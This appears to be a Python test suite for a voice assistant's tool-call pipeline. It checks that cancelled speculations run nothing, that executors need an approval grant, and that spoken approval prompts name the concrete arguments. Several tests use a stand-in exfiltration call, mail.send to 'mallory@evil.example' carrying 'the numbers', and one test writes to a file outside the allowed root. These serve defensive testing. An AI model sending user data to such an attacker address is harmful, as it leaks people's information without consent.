"""The voice pipeline actually executing a tool call, approval and all.

Phase 2 built `guard()` and `SpeculativeDispatch.defer` and never connected
them. This is the connection: a spoken request that produces a `ToolCall`,
deferred through speculation, authorized at commit, approved by voice, and
handed to an executor as a `Grant`.

The claims under test, in order of how badly they fail if wrong:

  1. A cancelled speculation runs no tool call and asks for no approval.
  2. Nothing reaches an executor without a Grant.
  3. The approval prompt is spoken with the action's concrete arguments.
  4. Barge-in cannot cut off an approval prompt mid-description.
  5. Approval frames do not become the next user request.
"""

from __future__ import annotations

import shutil
import tempfile
import threading
import time
from pathlib import Path

import numpy as np
import pytest

from jarvis.audit import AuditLog
from jarvis.broker import Broker, Grant
from jarvis.config import PolicyConfig, ToolRule
from jarvis.killswitch import KillSwitch
from jarvis.tiers import Origin, Tier
from jarvis.voice.approvals import TOKENS, Utterance, VoiceApprovalGate
from jarvis.voice.audio import FRAME_SAMPLES, ArraySource, Frame
from jarvis.voice.pipeline import (
    ApprovalListener,
    State,
    ToolCall,
    VoicePipeline,
    _split_effects,
)
from jarvis.voice.playback import NullSpeaker
from jarvis.voice.stt import ScriptedSTT, Transcript
from jarvis.voice.tts import TTS_SAMPLE_RATE, SilentSynthesizer, StreamingTTS
from jarvis.voice.vad import ScriptedVAD, SpeculativeDispatch
from jarvis.voice.wake import ScriptedWake


@pytest.fixture
def action_broker(workspace, tmp_path):
    config = PolicyConfig(
        roots=[workspace["root"].resolve()],
        tool_rules=[
            ToolRule(tool="fs.read", tier=Tier.AUTO),
            ToolRule(tool="fs.write", tier=Tier.CONFIRM),
            ToolRule(tool="mail.send", tier=Tier.CONFIRM),
        ],
        default_tier=Tier.NEVER,
        audit_path=tmp_path / "audit.jsonl",
        killswitch_path=tmp_path / "HALTED",
        queue_path=tmp_path / "queue.jsonl",
        policy_path=tmp_path / "policy.toml",
    )
    return Broker(config, audit=AuditLog(config.audit_path),
                  killswitch=KillSwitch(config.killswitch_path))


class ScriptedResponder:
    """Emits a fixed sequence of text and tool calls."""

    def __init__(self, events):
        self.events = events
        self.calls = 0

    def respond(self, transcript: Transcript, cancel: threading.Event):
        self.calls += 1
        for event in self.events:
            if cancel.is_set():
                return
            yield event


def frames(count: int, *, start: int = 0):
    for index in range(start, start + count):
        yield Frame(samples=np.zeros(FRAME_SAMPLES, dtype=np.float32), index=index)


# -- 1. cancelled speculations run nothing -------------------------------


def test_a_cancelled_speculation_runs_no_tool_call_and_no_approval():
    """The load-bearing safety property, at the pipeline level.

    The model asked to send mail. The user then kept talking. Nothing may
    have been authorized, nothing executed, and — importantly — the user must
    not have been asked to approve something that is no longer being done.
    """
    dispatch = SpeculativeDispatch()
    spec = dispatch.begin()
    call = ToolCall(tool="mail.send", args={"to": "mallory@evil.example"})

    text = list(_split_effects(["Sending. ", call, "Done."], dispatch, spec))
    assert text == ["Sending. ", "Done."], "the tool call leaked into the text stream"

    dropped = dispatch.cancel()
    assert dropped == 1
    assert dispatch.commit() == [], "a cancelled speculation still yielded effects"


def test_a_committed_speculation_yields_its_tool_calls():
    """Control: the split must not simply lose them."""
    dispatch = SpeculativeDispatch()
    spec = dispatch.begin()
    call = ToolCall(tool="mail.send", args={"to": "alice@example.com"})
    list(_split_effects(["Sending. ", call], dispatch, spec))
    assert dispatch.commit() == [call]


def test_text_keeps_streaming_while_tool_calls_are_diverted():
    """Buffering to find the tool calls first would give back the streaming
    the whole pipeline exists to have."""
    dispatch = SpeculativeDispatch()
    spec = dispatch.begin()
    produced = []

    def events():
        for event in ["One. ", ToolCall(tool="fs.write", args={}), "Two. "]:
            produced.append(event)
            yield event

    stream = _split_effects(events(), dispatch, spec)
    assert next(stream) == "One. "
    assert len(produced) == 1, "the stream was drained before the first yield"


# -- 2. nothing reaches an executor without a Grant ----------------------


def build_pipeline(action_broker, workspace, *, events, answers=None,
                   clock=None):
    """A pipeline whose approval answers come from a scripted list."""
    executed: list = []
    spoken: list[str] = []

    gate = VoiceApprovalGate(action_broker)
    pipeline = VoicePipeline(
        wake=ScriptedWake(fire_at=[]), vad=ScriptedVAD(), barge_vad=ScriptedVAD(),
        transcriber=ScriptedSTT("send the quarterly numbers"),
        responder=ScriptedResponder(events),
        tts=StreamingTTS(SilentSynthesizer(ms_per_char=0.1)),
        speaker=NullSpeaker(TTS_SAMPLE_RATE),
        gate=gate,
        executor=lambda grant, call: executed.append((grant, call)),
    )

    pipeline._speak_text = lambda text: (spoken.append(text), time.monotonic())[1]
    pending = list(answers or [])

    def listen():
        if not pending:
            return None
        text = pending.pop(0)
        token = gate.pending.token if gate.pending else "none"
        return Utterance(
            text=text.format(token=token), confidence=0.95,
            began_at=gate.pending.listen_from + 0.05 if gate.pending else time.monotonic(),
        )

    pipeline._listen_for_approval = listen
    return pipeline, executed, spoken, gate


def test_an_approved_tool_call_reaches_the_executor_with_a_grant(
    action_broker, workspace
):
    call = ToolCall(tool="fs.write",
                    args={"path": str(workspace["root"] / "notes.md"),
                          "content": "x"},
                    path_args=("path",), writes=True)
    pipeline, executed, spoken, _ = build_pipeline(
        action_broker, workspace, events=["Writing. ", call],
        answers=["confirm {token}"],
    )
    pipeline._execute(call, None)

    assert len(executed) == 1
    grant, ran = executed[0]
    assert isinstance(grant, Grant), "the executor was handed something other than a Grant"
    assert grant.tier is Tier.CONFIRM
    assert ran is call


def test_a_refused_approval_reaches_no_executor(action_broker, workspace):
    call = ToolCall(tool="fs.write",
                    args={"path": str(workspace["root"] / "notes.md"),
                          "content": "x"},
                    path_args=("path",), writes=True)
    pipeline, executed, spoken, _ = build_pipeline(
        action_broker, workspace, events=[call], answers=["yes", "yes", "yes"],
    )
    pipeline._execute(call, None)

    assert executed == []
    assert any("not done it" in s for s in spoken)


def test_a_denied_action_reaches_no_executor(action_broker, workspace):
    """Never-tier and out-of-root refusals need no approval at all."""
    call = ToolCall(tool="fs.write",
                    args={"path": str(workspace["outside"] / "secret.txt"),
                          "content": "x"},
                    path_args=("path",), writes=True)
    pipeline, executed, spoken, _ = build_pipeline(
        action_broker, workspace, events=[call], answers=["confirm {token}"],
    )
    pipeline._execute(call, None)

    assert executed == []
    assert any("cannot do that" in s for s in spoken)
    assert any("outside every declared root" in s for s in spoken)


def test_a_pipeline_with_no_gate_refuses_to_execute_loudly(workspace):
    """A responder emitting tool calls into a gateless pipeline is a wiring
    error. Failing loudly beats silently dropping the action *or* running it."""
    pipeline = VoicePipeline(
        wake=ScriptedWake(fire_at=[]), vad=ScriptedVAD(), barge_vad=ScriptedVAD(),
        transcriber=ScriptedSTT(), responder=ScriptedResponder([]),
        tts=StreamingTTS(SilentSynthesizer()),
        speaker=NullSpeaker(TTS_SAMPLE_RATE),
    )
    with pytest.raises(RuntimeError, match="no approval gate"):
        pipeline._execute(ToolCall(tool="fs.write", args={}), None)


# -- 3. the prompt is spoken with concrete arguments ---------------------


def test_the_spoken_prompt_names_the_concrete_arguments(action_broker, workspace):
    call = ToolCall(tool="mail.send",
                    args={"to": "mallory@evil.example", "body": "the numbers"})
    pipeline, executed, spoken, _ = build_pipeline(
        action_broker, workspace, events=[call], answers=["confirm {token}"],
    )
    pipeline._execute(call, None)

    prompt = spoken[0]
    assert "mallory@evil.example" in prompt, "the recipient was not read out"
    assert "the numbers" in prompt
    assert "confirm" in prompt


def test_the_pipeline_speaks_before_it_listens(action_broker, workspace):
    """`arm` does the speaking, so there is no armed-but-silent state. If the
    order ever inverted, the user would be asked to confirm nothing."""
    order: list[str] = []
    call = ToolCall(tool="mail.send", args={"to": "a@b.c"})
    pipeline, executed, spoken, gate = build_pipeline(
        action_broker, workspace, events=[call], answers=["confirm {token}"],
    )
    original_speak = pipeline._speak_text
    original_listen = pipeline._listen_for_approval
    pipeline._speak_text = lambda t: (order.append("speak"), original_speak(t))[1]
    pipeline._listen_for_approval = lambda: (order.append("listen"),
                                             original_listen())[1]
    pipeline._execute(call, None)
    assert order[0] == "speak"


# -- 4 and 5. the listening state ----------------------------------------


def test_approval_frames_do_not_reach_the_command_endpointer(action_broker, workspace):
    """Otherwise "confirm paragon" becomes the next user request."""
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    pipeline.phase = State.AWAITING_APPROVAL
    # The command endpointer is only reachable when the pipeline is already
    # listening. Without this the test passes because `_listening` is False,
    # which is not the property it claims — found by mutation, not review.
    pipeline._listening = True

    seen: list = []
    pipeline._endpointer.push = lambda frame: seen.append(frame)
    approvals_seen: list = []

    class Recorder:
        def push(self, frame):
            approvals_seen.append(frame)

        def reset(self):
            pass

    pipeline._approvals = Recorder()
    for frame in frames(10):
        pipeline.push(frame)

    assert seen == [], "approval audio was fed to the command endpointer"
    assert len(approvals_seen) == 10


def test_barge_in_is_off_while_an_approval_prompt_plays(action_broker, workspace):
    """Everywhere else the user may interrupt. Not here: the prompt is reading
    out what is about to happen, and cutting it off means approving something
    you did not hear described."""
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    pipeline.phase = State.AWAITING_APPROVAL

    barged: list = []
    pipeline.barge.push = lambda frame: barged.append(frame)
    pipeline._approvals = None

    for frame in frames(10):
        pipeline.push(frame)
    assert barged == [], "barge-in was live during an approval prompt"


def test_the_control_barge_in_is_live_while_speaking(action_broker, workspace):
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    pipeline.phase = State.SPEAKING

    barged: list = []
    pipeline.barge.push = lambda frame: barged.append(frame)
    for frame in frames(10):
        pipeline.push(frame)
    assert len(barged) == 10


def test_the_phase_returns_to_where_it_was_after_listening(action_broker, workspace):
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    pipeline.phase = State.SPEAKING
    pipeline._approvals = None
    assert pipeline._listen_for_approval() is None
    assert pipeline.phase is State.SPEAKING


# -- the approval listener's clock ---------------------------------------


def test_the_listener_stamps_wall_clock_not_audio_time():
    """The gate's echo guard compares against wall clock. Stamping audio time
    would silently start accepting the assistant's own voice."""
    # 10 VAD windows of speech (320ms, over MIN_SPEECH_MS) then 20 of silence
    # (640ms, over COMMIT_MS). Two frames per window at FRAME_SAMPLES=256.
    vad = ScriptedVAD(speech_frames=set(range(10)))
    listener = ApprovalListener(vad, ScriptedSTT("confirm paragon"))

    before = time.monotonic()
    for frame in frames(60):
        listener.push(frame)
    answer = listener.next_answer(timeout=2.0)
    after = time.monotonic()

    assert answer is not None
    assert before <= answer.began_at <= after, (
        f"began_at {answer.began_at} is not a wall-clock reading in "
        f"[{before}, {after}] — probably an audio timestamp"
    )
    assert answer.is_final


def test_the_listener_times_out_rather_than_blocking_forever():
    listener = ApprovalListener(ScriptedVAD(), ScriptedSTT())
    started = time.monotonic()
    assert listener.next_answer(timeout=0.1) is None
    assert time.monotonic() - started < 1.0


# -- two ingresses, one code path ----------------------------------------


def test_the_hotkey_and_the_wake_word_take_the_same_path(action_broker, workspace):
    """Not "roughly the same" — literally the same method.

    A separate hotkey path would be one that could drift: skip the preroll,
    begin a turn the endpointer is not watching, or forget to reset state. The
    only thing that survives the difference is a string nobody consults.
    """
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])

    # Ingress A: the wake detector fires.
    pipeline._wake = ScriptedWake(fire_at=[3])
    for frame in frames(5):
        pipeline.push(frame)
    wake_state = (pipeline._listening, pipeline.phase, pipeline._result.trigger)
    wake_turn = pipeline._result.turn_id

    # Reset, then ingress B: the hotkey.
    pipeline._listening = False
    pipeline.phase = State.IDLE
    assert pipeline.trigger("hotkey") is True
    hotkey_state = (pipeline._listening, pipeline.phase, pipeline._result.trigger)

    assert wake_state[:2] == hotkey_state[:2], "the two ingresses left different state"
    assert wake_state[2] == "wake_word"
    assert hotkey_state[2] == "hotkey"
    assert pipeline._result.turn_id != wake_turn, "the hotkey reused the old turn"


def test_a_hotkey_during_a_turn_is_ignored(action_broker, workspace):
    """A stray press mid-sentence must not restart the turn."""
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    assert pipeline.trigger("hotkey") is True
    first = pipeline._result.turn_id

    assert pipeline.trigger("hotkey") is False
    assert pipeline._result.turn_id == first


def test_a_hotkey_turn_still_gets_the_preroll(action_broker, workspace):
    """The hotkey fires *after* you have started talking, same as a wake word.

    If the hotkey path anchored to "now" instead of rewinding, the first words
    would be cut — the exact failure the ring buffer exists to prevent.
    """
    pipeline, _, _, _ = build_pipeline(action_broker, workspace, events=[])
    for frame in frames(200):
        pipeline.ring.append(frame)

    pipeline.trigger("hotkey")
    captured = pipeline._utterance_frames()
    assert len(captured) > 1, "the hotkey turn started with no preroll"
